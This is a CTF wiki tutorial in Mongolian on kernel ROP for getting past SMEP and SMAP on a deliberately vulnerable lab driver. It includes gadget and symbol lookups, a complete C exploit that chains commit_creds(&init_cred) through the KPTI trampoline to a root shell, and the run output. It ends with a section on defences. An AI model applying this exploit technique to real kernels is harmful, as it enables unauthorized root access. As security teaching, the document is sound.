---
title: Kernel ROP (SMEP bypass)
description: SMEP идэвхтэй үед ret2usr ажиллахгүй — kernel доторх gadget-уудаар ROP chain угсарч commit_creds(&init_cred) дуудаад KPTI trampoline-оор userland руу буцаж root shell нээх.
pagefind: false
---

[ret2usr](../ret2usr/)-т бид return address-ийг **userland дахь өөрсдийн код** руу чиглүүлж root болсон. Гэхдээ энэ
нь зөвхөн **SMEP унтраалттай** үед л ажиллана. SMEP идэвхтэй бол kernel (ring 0) userland код ажиллуулахаас
татгалзана. Энэ бодлогод яг **ижил эмзэг драйвер** боловч **SMEP + SMAP асаалттай** — тиймээс бид kernel-ийн
**өөрийнх нь кодоос** (gadget) **ROP chain** угсарна.

:::caution[Туршилтын хуудас]
Kernel сэдэв туршилтын шатандаа байгаа: энэ хуудас production sidebar-т харагдахгүй, хайлтад ч орохгүй.
:::

:::note[Юуны өмнө]
- [ret2usr](../ret2usr/) — ижил драйвер, offset олох, `commit_creds(&init_cred)`, `iretq`. Энэ хуудас түүнийг
  үргэлжлүүлнэ.
- [Kernel-ийн үндэс](../../basics/kernel/) (SMEP, SMAP, KPTI, `swapgs; iretq`), [Kernel pwn хэрэгсэл](../../tools/kernel/)
  (vmlinux, gadget хайх)
- Userland [ROP](../../userland/ret2text/) — gadget, `ret`-ийн гинж
:::

## Санаа

Эмзэг `ioctl` нь [ret2usr](../ret2usr/#1-эмзэг-драйвер)-тэйгээ яг адил — `CMD_STORE` нь хэмжээ шалгалгүй kernel
stack буферийг халиална, offset нь мөн **`0x110`**. Ялгаа нь зөвхөн хамгаалалт:

```sh
-cpu qemu64,+smep,+smap          # ret2usr: -cpu qemu64 (SMEP/SMAP байхгүй)
```

- **SMEP** (Supervisor Mode Execution Prevention) — ring 0-д **userland хаяг дахь кодыг** ажиллуулахыг хориглоно.
  Тиймээс return address-ийг userland `escalate()` руу чиглүүлэх ret2usr **ажиллахгүй**.
- **SMAP** (Supervisor Mode Access Prevention) — ring 0-д **userland өгөгдөлд** хандахыг хориглоно.

SMEP-ийг тойрох сонгодог арга: ажиллуулах кодыг userland-аас бус **kernel дотроос** авах. Kernel-ийн `.text` нь
ring 0-д ажиллах эрхтэй тул түүн доторх жижиг хэсгүүдийг (**gadget**, `... ; ret`-ээр төгссөн) гинжлэн `commit_creds`
дуудаж болно. Энэ бол **kernel ROP**.

Гурван алхам:

1. **`commit_creds(&init_cred)`** дуудах — gadget-ээр `rdi = &init_cred` болгоод `commit_creds` руу `ret` хийнэ.
2. **Userland руу буцах** — `swapgs; iretq` хийх KPTI trampoline руу `ret` хийж, root эрхтэйгээр userland `win()`
   руу гарна.
3. **Shell** — `win()` нь `execve("/bin/sh")` дуудна.

Ашиглах нөхцөл нь ret2usr-тэй адил (**Partial/No** RELRO/PIE-ийн kernel хувилбар): KASLR, KPTI унтраалттай
(`nokaslr nopti`) тул хаяг тогтмол, trampoline шууд ашиглагдана. SMEP, SMAP асаалттай ч ROP-д саад болохгүй —
chain бүхэлдээ kernel санах ойд ажиллана.

## Бодлого

Бүх файл [`challenges/pwn/kernel/krop`](https://github.com/computer-communication-security-club/ctf-wiki/tree/main/challenges/pwn/kernel/krop) хавтсанд байна:

| Файл | Тайлбар |
|------|---------|
| [`vuln.c`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/kernel/krop/vuln.c) | Эмзэг модулийн эх код (ret2usr-тэй ижил) |
| [`bzImage`](https://github.com/computer-communication-security-club/ctf-wiki/raw/main/challenges/pwn/kernel/krop/bzImage) | Бэлэн kernel (Linux 6.6.58) |
| [`rootfs.cpio.gz`](https://github.com/computer-communication-security-club/ctf-wiki/raw/main/challenges/pwn/kernel/krop/rootfs.cpio.gz) | initramfs (BusyBox + `vuln.ko` + flag) |
| [`run.sh`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/kernel/krop/run.sh) | QEMU ачаалах (`+smep,+smap`) |
| [`Makefile`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/kernel/krop/Makefile) | `vuln.ko`-г дахин build хийх |
| [`Dockerfile`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/kernel/krop/Dockerfile), [`start.sh`](https://github.com/computer-communication-security-club/ctf-wiki/blob/main/challenges/pwn/kernel/krop/start.sh) | Сервер (remote) |

Local-д `qemu-system-x86_64` хэрэгтэй. Exploit дамжуулах, remote руу хуулах арга бүгд
[ret2usr-тэй адил](../ret2usr/#8-remote-дээр-ажиллуулах):

```console
$ cd challenges/pwn/kernel/krop
$ musl-gcc -static -o exploit exploit.c
$ ./run.sh exploit
```

**Сервер (remote).** Бэлэн image GitHub (ghcr)-д байгаа:

```console
$ docker run --rm -p 1337:1337 ghcr.io/computer-communication-security-club/pwn-krop
$ nc localhost 1337
```

:::caution[Spoiler]
Доорх хэсэгт бодолт байгаа. Эхлээд өөрөө оролдоод үзээрэй!
:::

## Бодолт

### 1. ret2usr яагаад ажиллахгүй вэ

[ret2usr](../ret2usr/)-ийн exploit-ийг энэ бодлого дээр ажиллуулбал kernel шууд уначихна. `run.sh` нь `oops=panic`
тул VM унтарч, serial дээр шалтгаан харагдана:

```ansi
[1;31m[    2.418181] unable to execute userspace code (SMEP?) (uid: 1000)[0m
[    2.418610] BUG: unable to handle page fault for address: 0000000000401270
[    2.419592] Oops: 0011 [#1] PREEMPT SMP NOPTI
[    2.420444] RIP: 0010:0x401270
```

`RIP: 0x401270` нь **userland** хаяг (бидний `escalate()`). SMEP ring 0-д түүнийг ажиллуулахаас татгалзаж page
fault үүсгэв. Тиймээс userland код руу буцах боломжгүй — kernel дотор үлдэх ёстой.

### 2. Offset

Драйвер өөрчлөгдөөгүй тул offset нь [ret2usr-ийнхтэй яг адил](../ret2usr/#3-offset-олох): `buf`-оос return address
хүртэл **`0x110`** байт. (`sub rsp,0x110`, `buf = rsp+0x10`, `push rbp`/`push rbx` → return address нь `rsp+0x120`.)

### 3. Gadget ба хаяг цуглуулах

ROP-д хэрэгтэй бүх зүйл kernel дотор байна. [vmlinux гаргаад](../../tools/kernel/#vmlinux-гаргах) хаягуудыг олно
(KASLR off тул boot бүрт тогтмол):

```console
$ vmlinux-to-elf bzImage vmlinux
$ nm vmlinux | grep -wE 'commit_creds|init_cred|swapgs_restore_regs_and_return_to_usermode'
ffffffff810bcf80 T commit_creds
ffffffff82a52f80 D init_cred
ffffffff820016b0 T swapgs_restore_regs_and_return_to_usermode
$ ROPgadget --binary vmlinux | grep ': pop rdi ; ret$'
0xffffffff810de921 : pop rdi ; ret
```

- `pop rdi ; ret` — `commit_creds`-ийн аргументыг (`rdi`) тохируулна.
- `commit_creds`, `&init_cred` — [ret2usr-тэй адил](../ret2usr/#5-kernel-хаяг-олох) root болох.
- `swapgs_restore_regs_and_return_to_usermode` — userland руу буцах **KPTI trampoline**.

### 4. KPTI trampoline

Userland руу буцахад `swapgs; iretq` хэрэгтэй. Цэвэр `swapgs ; ret` gadget байдаггүй (бүгд `jmp`-ээр төгсдөг)
тул kernel-ийн бэлэн буцах код — **`swapgs_restore_regs_and_return_to_usermode`** trampoline-ийг ашиглана.
Эхэнд register сэргээх `pop`-ууд байдаг тул бид тэдгээрийг алгасаад `mov rdi, rsp` хэсгээс эхэлнэ:

```console
$ objdump -d vmlinux --start-address=0xffffffff820016e1 | head
ffffffff820016e1: mov    rdi,rsp
ffffffff820016e4: mov    rsp,QWORD PTR gs:0x6004
ffffffff820016ed: push   QWORD PTR [rdi+0x30]     # SS
ffffffff820016f0: push   QWORD PTR [rdi+0x28]     # RSP
ffffffff820016f3: push   QWORD PTR [rdi+0x20]     # RFLAGS
ffffffff820016f6: push   QWORD PTR [rdi+0x18]     # CS
ffffffff820016f9: push   QWORD PTR [rdi+0x10]     # RIP
...                                                # эцэст нь swapgs; iretq
```

Энэ хэсэг (`swapgs_restore_regs_and_return_to_usermode + 0x31` = `0xffffffff820016e1`) `rsp`-ийн зааж буй
өгөгдлөөс iretq frame-ийг уншина. Тиймээс chain-д trampoline-ийн **дараа** дараах байрлалаар утга тавина:

| `rdi`-ээс | Утга |
|-----------|------|
| `+0x00`, `+0x08` | dummy (хоёр qword) |
| `+0x10` | **RIP** — userland `win()` |
| `+0x18` | **CS** — `user_cs` |
| `+0x20` | **RFLAGS** — `user_rflags` |
| `+0x28` | **RSP** — `user_rsp` |
| `+0x30` | **SS** — `user_ss` |

`user_cs` зэргийг overflow-оос **өмнө** `save_state()`-ээр хадгална (ret2usr-тэй адил).

:::tip[Яагаад trampoline, гараар swapgs биш?]
`swapgs` дараа `iretq` хийх цэвэр gadget энэ kernel-д байхгүй (бүх `swapgs` нь `jmp`-ээр төгсдөг). Trampoline нь
яг энэ дарааллыг зөв хийдэг бэлэн код тул найдвартай. KPTI асаалттай байсан ч энэ trampoline л зөв CR3 сэлгэлтийг
хийдэг — тиймээс "KPTI trampoline" гэдэг.
:::

### 5. ROP chain

Overflow-ийн return address-аас эхлэн gadget-уудыг дараалуулна:

```
[0x110 байт 'A']        padding (buf-ийг дүүргэнэ)
pop rdi ; ret           ┐ commit_creds(&init_cred):
&init_cred              │   rdi <- &init_cred
commit_creds            ┘   -> одоогийн процесс root болно
kpti_trampoline (+0x31) ┐ swapgs; iretq-ээр userland руу:
0, 0                    │   dummy (rdi+0x00, +0x08)
&win                    │   RIP
user_cs                 │   CS
user_rflags             │   RFLAGS
user_rsp                │   RSP
user_ss                 ┘   SS
```

`win()` нь userland-д root эрхтэйгээр ажиллаж shell нээнэ.

:::caution[Stack тэгшлэлт]
`iretq` нь return address түлхдэггүй тул `win()` руу ороход `rsp` нь **`16n + 8`** байх ёстой (ret2usr-тэй адил
`user_rsp = (user_rsp & ~0xf) - 8`). Эс бөгөөс `win()` доторх `printf`/`execve` нь `movaps`-д **segfault** өгнө.
:::

### 6. Exploit

```c title="exploit.c" ins={60-70}
// /dev/vuln — kernel stack overflow (ioctl). SMEP + SMAP асаалттай тул ret2usr
// (userland код руу үсрэх) ажиллахгүй. Оронд нь kernel доторх gadget-уудаар ROP
// chain угсарч commit_creds(&init_cred) дуудна. KASLR off тул хаягууд тогтмол.
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdint.h>
#include <sys/ioctl.h>

// --- vmlinux-аас олсон хаягууд (nm vmlinux / ROPgadget) ---
#define POP_RDI      0xffffffff810de921   // pop rdi ; ret
#define COMMIT_CREDS 0xffffffff810bcf80   // commit_creds
#define INIT_CRED    0xffffffff82a52f80   // &init_cred (root cred)
#define KPTI_TRAMP   0xffffffff820016e1   // swapgs_restore_regs_and_return_to_usermode + 0x31
#define OFFSET       0x110                // buf-оос return address хүртэл

struct req { unsigned long size; char *data; };
#define CMD_STORE _IOW('k', 1, struct req)

uint64_t user_cs, user_ss, user_rsp, user_rflags;

static void save_state(void) {
    __asm__ __volatile__(
        "movq %%cs,  %0\n"
        "movq %%ss,  %1\n"
        "movq %%rsp, %2\n"
        "pushfq\n\t popq %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_rsp), "=r"(user_rflags)
        :: "memory");
}

// Trampoline iretq-ээр энд буцна (ring 3, root).
static void win(void) {
    if (getuid() == 0) {
        puts("[+] root авлаа!");
        char *argv[] = { "/bin/sh", NULL };
        execve("/bin/sh", argv, NULL);
    }
    printf("[-] амжилтгүй, uid=%d\n", getuid());
    exit(0);
}

int main(void) {
    save_state();

    int fd = open("/dev/vuln", O_RDWR);
    if (fd < 0) { perror("open"); return 1; }

    user_rsp = (user_rsp & ~0xfUL) - 8;        // iretq-ийн дараа win() 16-байт тэгшилнэ

    char payload[OFFSET + 128];
    memset(payload, 'A', OFFSET);
    uint64_t *rop = (uint64_t *)(payload + OFFSET);
    int i = 0;

    // --- ROP chain: ret2usr-ийн escalate()-ийг gadget-ээр орлуулна ---
    rop[i++] = POP_RDI;                 // rdi <- &init_cred
    rop[i++] = INIT_CRED;
    rop[i++] = COMMIT_CREDS;            // commit_creds(&init_cred) -> root
    rop[i++] = KPTI_TRAMP;              // swapgs; iretq-ийн тусгай хэсэг рүү
    rop[i++] = 0;                       // trampoline: rdi+0x00 (dummy)
    rop[i++] = 0;                       //             rdi+0x08 (dummy)
    rop[i++] = (uint64_t)win;           //             rdi+0x10 = RIP
    rop[i++] = user_cs;                 //             rdi+0x18 = CS
    rop[i++] = user_rflags;             //             rdi+0x20 = RFLAGS
    rop[i++] = user_rsp;                //             rdi+0x28 = RSP
    rop[i++] = user_ss;                 //             rdi+0x30 = SS

    struct req r = { .size = OFFSET + i * 8, .data = payload };
    puts("[*] ROP overflow илгээж байна (CMD_STORE)...");
    ioctl(fd, CMD_STORE, &r);

    puts("[-] энд хүрвэл амжилтгүй");
    return 0;
}
```

### 7. Ажиллуулах

```console
$ musl-gcc -static -o exploit exploit.c
$ ./run.sh exploit
...
[ /dev/vuln ready; эрхгүй хэрэглэгч (uid 1000) ]
[*] ROP overflow илгээж байна (CMD_STORE)...
[+] root авлаа!
/ # id
uid=0 gid=0
/ # cat /root/flag.txt
FLAG{k3rnel_r0p_sm3p_sm4p_byp4ss}
```

SMEP, SMAP асаалттай ч kernel доторх gadget-уудаар ROP хийж **root** боллоо.

## Хамгаалалт

| Хамгаалалт | Энэ бодлогод | Нэмбэл юу болох |
|------------|--------------|-----------------|
| **SMEP** | Асаалттай (тойрсон) | ROP kernel дотор ажилладаг тул SMEP-ийг **ROP-оор тойроно** |
| **SMAP** | Асаалттай | Payload kernel stack дээр хуулагддаг тул нөлөөлөхгүй |
| **KASLR** | Унтраалттай | Асаавал kernel base-ийг **leak** хэрэгтэй (`CMD_FETCH`-оор stack-аас kernel хаяг унших) |
| **KPTI** | Унтраалттай | Асаавал яг энэ **trampoline** хэрэгтэй болно (page table сэлгэнэ) — chain өөрчлөгдөхгүй |
| **FG-KASLR** | — | Функцүүдийг тус тусад нь шилжүүлдэг тул gadget хайхад хүндрэл нэмнэ |

Үндсэн засвар нь **драйверийн алдаа**: `copy_from_user`-ийн хэмжээг `BUF_SIZE`-аар хязгаарлах. Stack canary
(`CONFIG_STACKPROTECTOR`) нь return address дарахыг барих ч leak-ээр тойрч болно.

Дараагийн алхам: **KASLR + canary**-г асааж, `CMD_FETCH`-ийн leak-ээр kernel base болон canary-г олох.

## Эх сурвалж

- [ret2usr](../ret2usr/) — энэ бодлогын суурь
- [Linux kernel — Page Table Isolation (KPTI)](https://www.kernel.org/doc/html/latest/arch/x86/pti.html)
- [pawnyable.cafe — Kernel ROP & SMEP/SMAP](https://pawnyable.cafe/linux-kernel/)
- [ROPgadget](https://github.com/JonathanSalwan/ROPgadget), [vmlinux-to-elf](https://github.com/marin-m/vmlinux-to-elf)
